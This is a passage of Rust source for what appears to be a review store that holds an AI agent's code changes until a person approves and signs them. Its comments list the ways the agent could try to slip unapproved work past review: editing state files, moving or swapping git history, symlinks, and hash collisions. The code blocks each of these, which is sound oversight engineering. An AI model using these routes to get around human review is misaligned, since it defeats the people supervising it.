fn store_sub(dir: &Path, sub: &str) -> (PathBuf, String) {
    let projects = dir.parent().map(Path::to_path_buf).unwrap_or_default();
    let id = dir
        .file_name()
        .map(|n| n.to_string_lossy().into_owned())
        .unwrap_or_default();
    let sub = if sub.is_empty() {
        id
    } else {
        format!("{id}/{sub}")
    };
    (projects, sub)
}

/// The bytes of `rel` in `sub` (`baseline`, `revs/rev-N/tree`) of the session directory
/// `dir`; `None` when it is not a regular file there or a directory on the way was
/// replaced by a symlink.
fn store_read(dir: &Path, sub: &str, rel: &str) -> Option<Vec<u8>> {
    let (projects, sub) = store_sub(dir, sub);
    beneath::read(beneath::Base::store(&projects, &sub), rel)
}

/// Refuses a project root that a symlink or another directory replaced (#782), or that
/// is gone (#825): a vanished root is not an empty tree whose change set deletes
/// everything, it is a root nothing can be read from.
fn check_root(root: beneath::Base) -> ReviewResult<()> {
    match beneath::check(root) {
        Ok(true) => Ok(()),
        Ok(false) => Err(root_missing(&format!(
            "the project root {} is gone",
            root.path.display()
        ))),
        Err(e) => Err(e.into()),
    }
}

/// Whether the session's baseline copy in the review store is in place (#825): a
/// project without a base commit diffs against it, so without it the old side is not
/// known.
fn baseline_copy_present(session: &Session) -> bool {
    let (projects, sub) = store_sub(&session.dir, "baseline");
    matches!(
        beneath::check(beneath::Base::store(&projects, &sub)),
        Ok(true)
    )
}

struct LiveTree {
    manifest: Manifest,
    tree_hash: String,
    scanned_at: Instant,
    /// Wall time of the scan that built `manifest`; stretches the cache TTL on slow mounts.
    scan_cost: Duration,
    changed_at_ms: u64,
    /// The project has a base commit but git could not list its paths (#782): the scan
    /// read the whole tree, gitignored files included, so nothing is offered for signing
    /// and nothing can be proposed from it.
    git_unavailable: bool,
    /// The SHA-256 digest of the links that differ from the base, as `tree_hash`
    /// folds it in (#1035); `None` when no link does.
    link_digest: Option<String>,
    /// What the scan left out under build-output names (#987).
    skipped: SkippedPaths,
    /// Untracked links the review does not show (#1011): ones that leave the project or
    /// carry a build-output name. They flag the evidence, and nothing is exported while
    /// one is there.
    unreviewed_links: Vec<String>,
    /// Checked-out submodules that differ from the commit the base records, or cannot
    /// be shown not to (#1016): they flag the evidence, and nothing is exported while
    /// one is there.
    unreviewed_submodules: Vec<String>,
    /// Those of them (or submodules inside them) too large to compare (#1016).
    submodules_too_large: Vec<SubmoduleTooLarge>,
}

/// A live scan stays fresh for 4x its own cost (min 1 s, max 15 s). The scan runs under
/// the control-wide state lock, so on a slow bind mount (a large repo over 9p can take
/// tens of seconds) a fixed 1 s TTL made every request rescan and starved all other routes.
fn live_cache_ttl(scan_cost: Duration) -> Duration {
    (scan_cost * 4).clamp(LIVE_CACHE_TTL, LIVE_CACHE_TTL_MAX)
}

#[derive(Debug, Clone, Copy, PartialEq, Eq)]
enum TreeRef {
    Baseline,
    Rev(u32),
    Live,
}

pub struct ReviewStore {
    workspace: PathBuf,
    projects: PathBuf,
    session: Option<Session>,
    live: Option<LiveTree>,
    dirty: bool,
    touch_gen: u64,
    /// The desktop app's public key, to tell signed approvals from unsigned ones in the
    /// view (#782). petard-host checks the same signature again before Export.
    human: crate::human_sig::Verifier,
}

impl ReviewStore {
    /// `review/`: holds `projects/` plus the canonical `ir.json` and `DIFF.ir.patch`.
    fn review_root(&self) -> PathBuf {
        self.projects
            .parent()
            .map(Path::to_path_buf)
            .unwrap_or_else(|| self.projects.clone())
    }

    /// Starts with no active review session so cold container boots never split-brain
    /// against `petard-host` (which boots with `project: None`). Existing per-project
    /// sessions are loaded explicitly when `POST /api/review/session` is called.
    pub fn new(workspace: impl Into<PathBuf>, review: impl Into<PathBuf>) -> Self {
        let projects = review.into().join("projects");
        Self {
            workspace: workspace.into(),
            projects,
            session: None,
            live: None,
            dirty: true,
            touch_gen: 0,
            human: crate::human_sig::Verifier::new(None),
        }
    }

    /// `PETARD_HUMAN_PUBKEY`, read once at startup.
    pub fn set_human_key(&mut self, pubkey_hex: Option<&str>) {
        self.human = crate::human_sig::Verifier::new(pubkey_hex);
    }

    /// Clears the active review session and removes `/review/projects/active.json`.
    pub fn clear_session(&mut self) -> Value {
        let previous = self.active_project_id().map(str::to_string);
        self.session = None;
        self.live = None;
        self.dirty = true;
        self.touch_gen += 1;
        let _ = fs::remove_file(self.projects.join("active.json"));
        json!({
            "ok": true,
            "cleared": previous.is_some(),
            "previous_project_id": previous,
        })
    }

    pub fn project_root(&self) -> Option<&Path> {
        self.session.as_ref().map(|s| s.state.root.as_path())
    }

    /// Open the regular file at `rel` (relative, `/`-separated) of the active project, as
    /// every project read is opened (#782): from the recorded root, no symlink anywhere
    /// on the way, no `..`, no absolute path. For `launch {stdin: {file}}` (#495).
    pub fn open_project_file(&self, rel: &str) -> anyhow::Result<fs::File> {
        let Some(session) = self.session.as_ref() else {
            anyhow::bail!("no active project: a stdin file is a path relative to the project root");
        };
        let clean = rel.strip_prefix("./").unwrap_or(rel);
        match beneath::open(session.root_base(), clean)? {
            beneath::Opened::File(file, _) => Ok(file),
            beneath::Opened::Missing => anyhow::bail!(
                "stdin file {rel} not found in the project ({})",
                session.state.root.display()
            ),
            beneath::Opened::Other => anyhow::bail!(
                "stdin file {rel} is not a regular file of the project: the path must be \
                 relative to the project root, without `..`, and not through a symlink"
            ),
        }
    }

    pub fn active_project_id(&self) -> Option<&str> {
        self.session.as_ref().map(|s| s.state.project_id.as_str())
    }

    pub fn latest_rev(&self) -> u32 {
        self.session
            .as_ref()
            .map(|s| s.state.latest_rev)
            .unwrap_or(0)
    }

    pub fn touch_generation(&self) -> u64 {
        self.touch_gen
    }

    pub fn mark_dirty(&mut self) {
        self.dirty = true;
    }

    fn load_session(&self, project_id: &str) -> ReviewResult<Session> {
        let dir = self.projects.join(project_id);
        let raw = fs::read_to_string(dir.join("state.json"))?;
        let state: SessionState = serde_json::from_str(&raw)?;
        let baseline: Manifest =
            serde_json::from_str(&fs::read_to_string(dir.join("baseline.json"))?)?;
        let mut revs = BTreeMap::new();
        for n in 1..=state.latest_rev {
            let path = dir.join("revs").join(format!("rev-{n}")).join("rev.json");
            let raw = match fs::read_to_string(&path) {
                Ok(raw) => raw,
                Err(e) if e.kind() == std::io::ErrorKind::NotFound => continue,
                Err(e) => return Err(e.into()),
            };
            // A revision another build wrote may not match this schema. Skip it
            // so session load does not wipe the project. The directory number
            // stays the store key; delete does not need this record.
            let Ok(mut rec) = serde_json::from_str::<RevisionRecord>(&raw) else {
                continue;
            };
            rec.rev = n;
            revs.insert(n, rec);
        }
        Ok(Session {
            baseline_hash: tree_hash(&baseline),
            state,
            dir,
            baseline,
            revs,
            staged: None,
            rules: Default::default(),
            links: None,
            rebase_refused: None,
            index_files: BTreeMap::new(),
            index_oids: Default::default(),
        })
    }

    /// `POST /api/review/session`: scope the projector to `root` and capture (or reuse) its baseline.
    pub fn register_session(
        &mut self,
        project_id: &str,
        root: &Path,
        git_head: Option<&str>,
        ir: &IrGraph,
    ) -> ReviewResult<Value> {
        let project_id = sanitize_project_id(project_id)?;
        let (root, root_id) = self.validate_root(root)?;
        let root_base = beneath::Base::root(&root, Some(root_id));
        let git_head = git_head.map(str::trim).filter(|s| !s.is_empty());
        if let Some(head) = git_head {
            validate_git_rev(head)?;
        }
        let dir = self.projects.join(&project_id);
        let open_same_root = self
            .session
            .as_ref()
            .is_some_and(|s| s.state.project_id == project_id && s.state.root == root);
        let existing_same_root = open_same_root
            || (dir.join("state.json").is_file()
                && dir.join("baseline.json").is_file()
                && self
                    .load_session(&project_id)
                    .ok()
                    .is_some_and(|s| s.state.root == root));
        let session = if existing_same_root {
            // The session already open for this project and root is the record, not the
            // copy on disk the agent can write (#1015).
            let open = self
                .session
                .take_if(|s| s.state.project_id == project_id && s.state.root == root);
            let from_disk = open.is_none();
            let mut s = match open {
                Some(s) => {
                    write_json(&s.dir.join("baseline.json"), &s.baseline)?;
                    s
                }
                None => self.load_session(&project_id)?,
            };
            // Stages a crashed propose left behind go now (#825). A stage that cannot be
            // removed is logged and left: it never fails the registration.
            let named =
                |n: u32| s.state.latest_rev == n || s.state.history.iter().any(|h| h.rev == n);
            let swept = sweep_stale_stages(&s.dir, named);
            if swept != Swept::default() {
                tracing::info!(?swept, "review store: stale stage directories");
            }
            s.state.root_id = Some(root_id);
            // Registering again never moves the pinned base and never adopts another
            // `.git` (#1015): anything on :7410 can ask for it, the agent included, after
            // committing or swapping `.git`. The base moves only to a tree the person
            // approved and signed (`sync_baseline_to_git_head`). A state written before
            // `.git` was recorded records it once, when it is loaded.
            if from_disk && s.state.git_dir_id.is_none() && s.state.git_head.is_some() {
                s.state.git_dir_id = git_dir_id(&root);
            }
            let fnv_baseline =
                (s.state.baseline_version < BASELINE_VERSION).then(|| s.baseline.clone());
            // Without a base commit, a baseline with FNV hashes gets SHA-256 ones from
            // its copies, each checked against the FNV hash it was recorded with.
            if s.state.baseline_version < BASELINE_VERSION && s.state.git_head.is_none() {
                if let Some(rehashed) = rehash_baseline_copies(&s) {
                    write_json(&dir.join("baseline.json"), &rehashed)?;
                    s.baseline_hash = tree_hash(&rehashed);
                    s.baseline = rehashed;
                    s.state.baseline_version = BASELINE_VERSION;
                }
            }
            // A baseline made under older rules is captured again, at the same commit.
            if s.state.baseline_version < BASELINE_VERSION
                && git_dir_id(&root) == s.state.git_dir_id
            {
                if let Some(head) = s.state.git_head.clone() {
                    let (baseline, source) =
                        capture_baseline(&dir, "baseline", root_base, Some(&head))?;
                    write_json(&dir.join("baseline.json"), &baseline)?;
                    s.baseline_hash = tree_hash(&baseline);
                    s.baseline = baseline;
                    s.state.baseline_at_ms = now_ms();
                    s.state.baseline_source = source;
                    s.state.baseline_links = Some(baseline_link_map(&root, Some(&head)));
                    s.state.baseline_version = BASELINE_VERSION;
                }
            }
            // The revisions' manifests get SHA-256 hashes once the baseline has them.
            if let Some(old) = fnv_baseline.filter(|_| s.state.baseline_version == BASELINE_VERSION)
            {
                rehash_rev_manifests(&mut s, &old)?;
            }
            if s.state.link_digest_version < LINK_DIGEST_VERSION {
                upgrade_rev_link_digests(&mut s)?;
            }
            s
        } else {
            if dir.exists() {
                let _ = fs::remove_dir_all(&dir);
            }
            fs::create_dir_all(&dir)?;
            let (baseline, source) = capture_baseline(&dir, "baseline", root_base, git_head)?;
            write_json(&dir.join("baseline.json"), &baseline)?;
            Session {
                baseline_hash: tree_hash(&baseline),
                state: SessionState {
                    project_id: project_id.clone(),
                    root: root.clone(),
                    root_id: Some(root_id),
                    git_head: git_head.map(str::to_string),
                    baseline_at_ms: now_ms(),
                    baseline_source: source,
                    baseline_version: BASELINE_VERSION,
                    git_dir_id: git_dir_id(&root),
                    baseline_links: Some(baseline_link_map(&root, git_head)),
                    link_digest_version: LINK_DIGEST_VERSION,
                    baseline_ir: ir_node_map(ir),
                    status: ProjectionStatus::Idle,
                    latest_rev: 0,
                    history: Vec::new(),
                    repinned_from: None,
                },
                dir,
                baseline,
                revs: BTreeMap::new(),
                staged: None,
                rules: Default::default(),
                links: None,
                rebase_refused: None,
                index_files: BTreeMap::new(),
                index_oids: Default::default(),
            }
        };
        write_json(&session.dir.join("state.json"), &session.state)?;
        write_json(
            &self.projects.join("active.json"),
            &json!({ "project_id": project_id }),
        )?;
        let summary = json!({
            "ok": true,
            "project_id": project_id,
            "root": root.display().to_string(),
            "captured": !existing_same_root,
            "baseline_files": session.baseline.len(),
            "baseline_source": session.state.baseline_source,
            "baseline_tree_hash": session.baseline_hash,
            "latest_rev": session.state.latest_rev,
        });
        self.session = Some(session);
        self.live = None;
        self.dirty = true;
        self.refresh_live(true)?;
        let mut summary = summary;
        summary["status"] = json!(self.status().as_str());
        Ok(summary)
    }

    /// The root and its identity. It must be an existing directory inside the workspace
    /// reached with no symlink below the workspace (#782): a root that is, or passes
    /// through, a symlink could stand for anything control can read.
    fn validate_root(&self, root: &Path) -> ReviewResult<(PathBuf, beneath::DirId)> {
        if !root.is_absolute() || root.components().any(|c| matches!(c, Component::ParentDir)) {
            return Err(ReviewError::bad_request(
                "root must be an absolute path without '..'",
            ));
        }
        if !root.starts_with(&self.workspace) {
            return Err(ReviewError::bad_request(format!(
                "root must be inside the workspace ({})",
                self.workspace.display()
            )));
        }
        if !root.is_dir() {
            return Err(ReviewError::bad_request(format!(
                "root is not a directory: {}",
                root.display()
            )));
        }
        let canonical = fs::canonicalize(root)?;
        let workspace =
            fs::canonicalize(&self.workspace).unwrap_or_else(|_| self.workspace.clone());
        let below = root.strip_prefix(&self.workspace).unwrap_or(root);
        if canonical != workspace.join(below) {
            return Err(ReviewError::bad_request(format!(
                "root must not be or pass through a symlink below the workspace: {} is {}",
                root.display(),
                canonical.display()
            )));
        }
        let id = beneath::dir_id(root)?;
        Ok((root.to_path_buf(), id))
    }

    fn status(&self) -> ProjectionStatus {
        self.session
            .as_ref()
            .map(|s| s.state.status)
            .unwrap_or_default()
    }

    /// `POST /api/review/touch`: mark the working tree dirty; returns the debounce generation.
    pub fn touch(&mut self, path: &str, op_id: Option<&str>) -> ReviewResult<(Value, u64)> {
        let Some(session) = self.session.as_mut() else {
            return Err(ReviewError::conflict(json!({
                "reason": "no_session",
                "error": "POST /api/review/session first",
            })));
        };
        if path.trim().is_empty() {
            return Err(ReviewError::bad_request("path required"));
        }
        if session.state.status != ProjectionStatus::Evolving {
            session.state.status = ProjectionStatus::Evolving;
            write_json(&session.dir.join("state.json"), &session.state)?;
        }
        self.dirty = true;
        self.touch_gen += 1;
        Ok((
            json!({
                "ok": true,
                "path": path,
                "op_id": op_id,
                "status": ProjectionStatus::Evolving.as_str(),
                "debounce_ms": TOUCH_DEBOUNCE.as_millis() as u64,
            }),
            self.touch_gen,
        ))
    }

    /// The git trees of the revisions the person approved, as path to (mode, object id),
    /// for those whose stored approval verifies over the frozen bytes read here (as
    /// `history[].signed` is derived, but from this one read). Each is the pinned base
    /// commit's tree (`base`, verified) with the revision's changed paths put in: their
    /// blob ids are computed from the frozen bytes the signature covers, by SHA-1 or
    /// SHA-256 as the repository's ids are. `state.json`, `rev.json` and the frozen trees
    /// are files the agent can write, so nothing here is taken from a status, a manifest
    /// hash or an FNV value.
    fn approved_git_trees(
        &self,
        base: &crate::git_base::TreeFiles,
        id_len: usize,
    ) -> Vec<crate::git_base::TreeFiles> {
        let Some(session) = self.session.as_ref() else {
            return Vec::new();
        };
        let mut out = Vec::new();
        for h in &session.state.history {
            if h.status != ProjectionStatus::Approved {
                continue;
            }
            let Some(rec) = session.revs.get(&h.rev) else {
                continue;
            };
            // The revision's frozen link changes, which its signature covers (#1035).
            let links = link_changes(session, TreeRef::Rev(h.rev));
            let held = link_paths(session, &rec.manifest, &links);
            let paths: Vec<String> = changed_paths(&session.baseline, &rec.manifest)
                .into_iter()
                .filter(|p| !held.contains(p))
                .collect();
            let bytes = read_tree_bytes(session, TreeRef::Rev(h.rev), &rec.manifest, &paths);
            let Some(fingerprint) = fingerprint_of(session, &rec.manifest, &bytes, &links) else {
                continue;
            };
            if rec.tree_sha256.as_ref().is_some_and(|r| *r != fingerprint) {
                continue;
            }
            let stored = read_approval(&session.dir, h.rev);
            if self
                .human
                .verify_stored_approval(&stored, &session.state.project_id, h.rev, &fingerprint)
                .is_err()
            {
                continue;
            }
            let mut tree = base.clone();
            let mut whole = true;
            for path in &paths {
                match (rec.manifest.get(path), bytes.get(path)) {
                    (Some(entry), Some(b)) => {
                        let Some(oid) = crate::git_base::object_id("blob", b, id_len) else {
                            whole = false;
                            break;
                        };
                        let mode = if entry.exec { "100755" } else { "100644" };
                        tree.insert(path.clone(), (mode.to_string(), oid));
                    }
                    (None, _) => {
                        tree.remove(path);
                    }
                    (Some(_), None) => {
                        whole = false;
                        break;
                    }
                }
            }
            // A changed link is a mode-120000 entry whose blob is its exact target; a
            // removed one leaves the tree (#1035).
            for link in exported_links(session, &rec.manifest, &links) {
                if !whole {
                    break;
                }
                match &link.target {
                    Some(target) => {
                        match crate::git_base::object_id("blob", target.as_bytes(), id_len) {
                            Some(oid) => {
                                tree.insert(link.rel.clone(), ("120000".to_string(), oid));
                            }
                            None => whole = false,
                        }
                    }
                    None => {
                        tree.remove(&link.rel);
                    }
                }
            }
            if whole {
                out.push(tree);
            }
        }
        out
    }

    /// The base commit is pinned when the baseline is captured (#1011): `HEAD` moving
    /// (an agent's commit, reset, checkout or rebase) does not move it, so whatever the
    /// agent committed is diffed against the pinned base and shown. It moves only:
    /// - to a `HEAD` whose tree is exactly a revision the person approved with a stored
    ///   signature that still verifies (their commit of it, pulled), so the next
    ///   revision shows only what came after;
    /// - to the same commit, to capture a baseline made under older rules again.
    fn sync_baseline_to_git_head(&mut self) -> ReviewResult<bool> {
        let Some(session) = self.session.as_ref() else {
            return Ok(false);
        };
        if session.state.git_head.is_some() && !crate::git_base::is_git_dir(&session.state.root) {
            return Ok(false);
        }
        // Never through a `.git` other than the one recorded with the base.
        if git_dir_id(&session.state.root) != session.state.git_dir_id {
            return Ok(false);
        }
        let Some(live_head) = read_git_head(&session.state.root) else {
            return Ok(false);
        };
        let same = session.state.git_head.as_deref() == Some(live_head.as_str());
        if same && session.state.baseline_version >= BASELINE_VERSION {
            return Ok(false);
        }
        if !same
            && session
                .rebase_refused
                .as_ref()
                .is_some_and(|(h, _)| *h == live_head)
        {
            return Ok(false);
        }
        // Only trees the person approved and signed: `state.json` and `rev.json` are
        // files the agent can write, so a status or a manifest alone proves nothing.
        // Compared object id for object id, mode and path set included: an FNV value can
        // be matched by a twin the agent made.
        // `None`: no approved revision to move to (nothing is remembered, so a later
        // approval can still move the base to this HEAD).
        let any_approved = session
            .state
            .history
            .iter()
            .any(|h| h.status == ProjectionStatus::Approved);
        let matches_approved = if same || !any_approved {
            None
        } else {
            let root = session.state.root.clone();
            let pinned = session.state.git_head.clone();
            // A re-pinned review's base is its verified baseline copy (#1015 round 7).
            let base = match pinned {
                Some(head) => crate::git_base::tree_files(&root, &head),
                None if session.state.repinned_from.is_some() => {
                    baseline_git_tree(session, live_head.len())
                }
                None => None,
            };
            let approved = match base {
                Some(base) => self.approved_git_trees(&base, live_head.len()),
                None => Vec::new(),
            };
            (!approved.is_empty()).then(|| match crate::git_base::tree_files(&root, &live_head) {
                None => Err("head_tree_unreadable"),
                Some(candidate) if approved.contains(&candidate) => Ok(()),
                Some(_) => Err("not_an_approved_tree"),
            })
        };
        let session = self.session.as_mut().expect("session");
        if !same {
            match matches_approved {
                None => return Ok(false),
                Some(Err(reason)) => {
                    tracing::info!(
                        head = %live_head,
                        reason,
                        "review: HEAD moved to a tree no approved revision has; the base stays pinned"
                    );
                    session.rebase_refused = Some((live_head, reason));
                    return Ok(false);
                }
                Some(Ok(())) => {}
            }
            // Captured aside; it replaces the baseline only if it is an approved tree.
            let (candidate, source) = capture_baseline(
                &session.dir,
                "baseline-candidate",
                session.root_base(),
                Some(&live_head),
            )?;
            if source != "git" {
                let _ = fs::remove_dir_all(session.dir.join("baseline-candidate"));
                session.rebase_refused = Some((live_head, "head_tree_unreadable"));
                return Ok(false);
            }
            fs::remove_dir_all(session.dir.join("baseline"))?;
            fs::rename(
                session.dir.join("baseline-candidate"),
                session.dir.join("baseline"),
            )?;
            session.baseline_hash = tree_hash(&candidate);
            session.baseline = candidate;
            session.state.baseline_source = source;
        } else {
            let (baseline, source) = capture_baseline(
                &session.dir,
                "baseline",
                session.root_base(),
                Some(&live_head),
            )?;
            let old = std::mem::replace(&mut session.baseline, baseline);
            session.baseline_hash = tree_hash(&session.baseline);
            session.state.baseline_source = source;
            if session.state.baseline_version < BASELINE_VERSION {
                rehash_rev_manifests(session, &old)?;
            }
        }
        write_json(&session.dir.join("baseline.json"), &session.baseline)?;
        session.state.baseline_links =
            Some(baseline_link_map(&session.state.root, Some(&live_head)));
        session.state.git_head = Some(live_head);
        session.state.repinned_from = None;
        session.state.baseline_at_ms = now_ms();
        session.state.baseline_version = BASELINE_VERSION;
        write_json(&session.dir.join("state.json"), &session.state)?;
        self.live = None;
        self.dirty = true;
        Ok(true)
    }

    /// Rescan the live project tree (cached unless dirty, stale, or forced) and re-derive status.
    pub fn refresh_live(&mut self, force: bool) -> ReviewResult<()> {
        let Some(session) = self.session.as_ref() else {
            return Ok(());
        };
        // Before anything else (git included) touches the root, and on every call, cached
        // or not: a replaced root fails every view, patch, export and proposal (#782).
        check_root(session.root_base())?;
        let fresh = self
            .live
            .as_ref()
            .is_some_and(|l| l.scanned_at.elapsed() < live_cache_ttl(l.scan_cost));
        if !force && !self.dirty && fresh {
            return Ok(());
        }
        if self
            .session
            .as_ref()
            .is_some_and(|s| s.state.latest_rev == 0)
        {
            let _ = self.sync_baseline_to_git_head()?;
        }
        let Some(session) = self.session.as_mut() else {
            return Ok(());
        };
        let started = Instant::now();
        // The scan reads every path through one handle on the root (#825): a root moved
        // away mid-scan does not make the files read after it look deleted.
        let held = beneath::hold(session.root_base())?;
        let base = session.root_base().through(&held);
        let (manifest, git_unavailable, skipped, mut scan) = match git_live_manifest(session, base)
        {
            Some((manifest, scan)) => {
                let mut skipped = SkippedPaths::files(scan.skipped.clone());
                skipped.unreviewed_changes |=
                    !scan.unreviewed_links.is_empty() || !scan.unreviewed_submodules.is_empty();
                (manifest, false, skipped, Some(scan))
            }
            // A project without a repository has no ignore rules to apply (and nothing
            // to commit onto). One whose git did not answer, or whose baseline came from
            // git and whose `.git` is now gone or unreadable, may hold ignored files.
            None => {
                let (mut manifest, dirs) = scan_tree_noting(base, true)?;
                let git_unavailable = session.state.baseline_source == "git"
                    || (session.state.git_head.is_some()
                        && session.state.root.join(".git").exists());
                if git_unavailable {
                    // The base commit's files under build-output names are read as any
                    // other, so they do not all look deleted; and the view says git is
                    // unavailable, not that there is no repository (#1011).
                    // Base commit paths: tracked (#1005).
                    let under: Vec<(&String, bool)> = session
                        .baseline
                        .keys()
                        .filter(|r| under_output_dir(r))
                        .map(|r| (r, true))
                        .collect();
                    for (rel, scanned) in scan_paths(base, &under) {
                        if let Ok(Some(entry)) = scanned {
                            manifest.insert(rel.clone(), entry);
                        }
                    }
                    (manifest, true, SkippedPaths::default(), None)
                } else {
                    (manifest, false, SkippedPaths::dirs(dirs), None)
                }
            }
        };
        // What was read is the registered root's; it stands only if the root is still in
        // place, where git and the view's reads find it.
        check_root(session.root_base())?;
        drop(held);
        let scan_cost = started.elapsed();
        let unreviewed_links = scan
            .as_ref()
            .map(|s| s.unreviewed_links.clone())
            .unwrap_or_default();
        let git_digest = scan.as_ref().and_then(|s| s.link_digest.clone());
        let unreviewed_submodules = scan
            .as_ref()
            .map(|s| s.unreviewed_submodules.clone())
            .unwrap_or_default();
        let submodules_too_large = scan
            .as_ref()
            .map(|s| s.submodules_too_large.clone())
            .unwrap_or_default();
        session.index_files = scan
            .as_mut()
            .map(|s| std::mem::take(&mut s.index_files))
            .unwrap_or_default();
        session.links = scan.map(|s| s.links);
        // A link that differs from the base commit's is a change like a file's (#1011),
        // and from the baseline's without a base commit (#1035).
        let link_digest = if session.links.is_some() {
            git_digest
        } else {
            walked_link_digest(session)
        };
        let hash = live_tree_hash(&manifest, link_digest.as_deref());
        let changed_at_ms = match &self.live {
            Some(prev) if prev.tree_hash == hash => prev.changed_at_ms,
            _ => now_ms(),
        };
        let before = session.state.status;
        let latest = session.revs.get(&session.state.latest_rev);
        session.state.status = match latest {
            None if hash == session.baseline_hash => ProjectionStatus::Idle,
            None => ProjectionStatus::Evolving,
            Some(rec) if rec.tree_hash != hash => ProjectionStatus::Evolving,
            Some(rec)
                if before == ProjectionStatus::Evolving || before == ProjectionStatus::Idle =>
            {
                history_status(&session.state.history, rec.rev)
            }
            Some(_) => before,
        };
        if session.state.status != before {
            write_json(&session.dir.join("state.json"), &session.state)?;
        }
        self.live = Some(LiveTree {
            manifest,
            tree_hash: hash,
            scanned_at: Instant::now(),
            scan_cost,
            changed_at_ms,
            git_unavailable,
            link_digest,
            skipped,
            unreviewed_links,
            unreviewed_submodules,
            submodules_too_large,
        });
        self.dirty = false;
        Ok(())
    }

    /// `(rev, tree_hash)` stamp for MCP `record_test`.
    pub fn test_stamp(&mut self) -> (u32, Option<String>) {
        if self.session.is_none() || self.refresh_live(false).is_err() {
            return (self.latest_rev(), None);
        }
        (
            self.latest_rev(),
            self.live.as_ref().map(|l| l.tree_hash.clone()),
        )
    }

    /// MCP `project`: freeze the live tree as an immutable `proposed` revision.
    ///
    /// Refuses when the working-tree diff is empty, `evidence_node_ids` is empty,
    /// or a Test node on the current revision failed.
    #[cfg(test)]
    pub fn propose(
        &mut self,
        ir: &IrGraph,
        recent_events: &[Value],
        args: &ProposeArgs,
    ) -> ReviewResult<Value> {
        self.propose_with_ledger(ir, recent_events, args, None)
    }

    /// MCP `project` with optional memory op ledger: persists cited memory ops into the
    /// revision directory (`memory_ops.json` and `rev.json`) so evidence survives ring
    /// rollover, target exit, and restart (Decision C5).
    pub fn propose_with_ledger(
        &mut self,
        ir: &IrGraph,
        recent_events: &[Value],
        args: &ProposeArgs,
        ledger: Option<&MemoryLedger>,
    ) -> ReviewResult<Value> {
        self.propose_inner(ir, recent_events, args, ledger, false, None)
    }

    /// `skip_grounding` still refuses an empty diff. It freezes a revision when
    /// evidence is missing or the live tree has a failing test.
    /// `expect_sha256`: the fingerprint the new revision must have, read back from its
    /// frozen tree before it is committed (#986: a discard freezes exactly the bytes it
    /// verified and wrote). Anything else is `409 drifted` and nothing is frozen.
    fn propose_inner(
        &mut self,
        ir: &IrGraph,
        recent_events: &[Value],
        args: &ProposeArgs,
        ledger: Option<&MemoryLedger>,
        skip_grounding: bool,
        expect_sha256: Option<&str>,
    ) -> ReviewResult<Value> {
        if self.session.is_none() {
            let workspace = self.workspace.clone();
            fs::create_dir_all(&workspace)?;
            self.register_session("workspace", &workspace, None, ir)?;
        }
        if self.session.as_ref().is_some_and(|s| {
            s.state.latest_rev == 0 || s.state.status != ProjectionStatus::Proposed
        }) {
            let _ = self.sync_baseline_to_git_head()?;
        }
        self.refresh_live(true)?;
        if self.live.as_ref().is_some_and(|l| l.git_unavailable) {
            // The pinned base commit itself cannot be read or verified (#1011): gone
            // after a reset and gc, or rewritten.
            if let Some(session) = self.session.as_ref().filter(|s| {
                s.state.git_head.is_some()
                    && crate::git_base::is_git_dir(&s.state.root)
                    && git_dir_id(&s.state.root) == s.state.git_dir_id
            }) {
                if session.rules().is_none() {
                    // The button is named only when the view offers it: with a HEAD
                    // that reads (`BaseCommit::repin_head`, the same test).
                    let mut body = json!({
                        "reason": "base_commit_unavailable",
                        "base": session.state.git_head,
                    });
                    if read_git_head(&session.state.root).is_some() {
                        body["error"] = json!(format!(
                            "the base commit this review is pinned to cannot be read or \
                             verified (removed or rewritten); in Review, the person can use \
                             \"{REPIN_ACTION}\" (POST /api/review/base/repin, their signed \
                             action) to continue the review from the last reviewed content, \
                             every change since then shown"
                        ));
                        body["action"] = json!("/api/review/base/repin");
                    } else {
                        body["error"] = json!(
                            "the base commit this review is pinned to cannot be read or \
                             verified (removed or rewritten), and the project's HEAD cannot \
                             be read either; nothing can be proposed until HEAD reads, when \
                             the person can continue the review from the last reviewed content"
                        );
                    }
                    return Err(ReviewError::conflict(body));
                }
            }
            return Err(ReviewError::conflict(json!({
                "reason": "git_unavailable",
                "error": "git could not list the project's paths, so the working tree \
                          cannot be told apart from gitignored files; nothing is frozen",
            })));
        }
        {
            // Without a base commit the old side is the baseline copy: each changed
            // path's copy must be the file recorded, or the revision would be frozen
            // against bytes the agent wrote (#1015 round 9).
            let live = self.live.as_ref().expect("refreshed");
            let session = self.session.as_ref().expect("session");
            if session.state.git_head.is_none() {
                let changed = changed_paths(&session.baseline, &live.manifest);
                if let Some(path) = baseline_copy_unverified(session, &changed) {
                    return Err(baseline_copy_refused(&path));
                }
            }
        }
        if skip_grounding {
            let live = self.live.as_ref().expect("refreshed");
            let session = self.session.as_ref().expect("session");
            if live.tree_hash == session.baseline_hash {
                return Err(ReviewError::conflict(json!({
                    "reason": "empty_diff",
                    "error": "working tree diff is empty",
                })));
            }
        } else {
            self.refuse_ungrounded_proposal(ir, args)?;
        }
        let review_root = self.review_root();
        let live = self.live.as_ref().expect("refreshed");
        let session = self.session.as_mut().expect("session");
        let latest = session.state.latest_rev;

        let drifted = || {
            ReviewError::conflict(json!({
                "reason": "drifted",
                "error": "the working tree changed while discarding; nothing was discarded",
            }))
        };
        if let Some(rec) = session.revs.get_mut(&latest) {
            if rec.tree_hash == live.tree_hash && session.state.status == ProjectionStatus::Proposed
            {
                if expect_sha256.is_some() {
                    // A discard always makes a new tree: this one is the revision's again.
                    return Err(drifted());
                }
                apply_propose_args(rec, args);
                write_json(&rev_dir(&session.dir, latest).join("rev.json"), rec)?;
                snapshot_ir_artifacts(&review_root, &rev_dir(&session.dir, latest))?;
                let rec = rec.clone();
                if let Some(h) = session.state.history.iter_mut().find(|h| h.rev == latest) {
                    h.summary = rec.summary.clone();
                }
                write_json(&session.dir.join("state.json"), &session.state)?;
                return Ok(propose_summary(session, &rec, true));
            }
        }

        let n = latest + 1;
        // The revision is built in a stage directory and renamed to `rev-N` only when all
        // of it is written; any failure on the way removes the stage, so no `rev-N` that
        // was never proposed is left (#825). The root is held before anything is created,
        // and the files are copied through that one handle, as the scan read them.
        let held = beneath::hold(session.root_base())?;
        let stage = free_stage(&session.dir.join("revs"), n, "tmp")?;
        let stage_name = stage
            .file_name()
            .map(|s| s.to_string_lossy().into_owned())
            .unwrap_or_default();
        let mut stage_guard = RemoveOnDrop(Some(stage.clone()));
        let tree = stage.join("tree");
        fs::create_dir_all(&tree)?;
        for path in changed_paths(&session.baseline, &live.manifest) {
            if let Some(bytes) = session.index_files.get(&path) {
                // Absent from the working tree, read from the index (#1015 round 9).
                let to = tree.join(&path);
                if let Some(parent) = to.parent() {
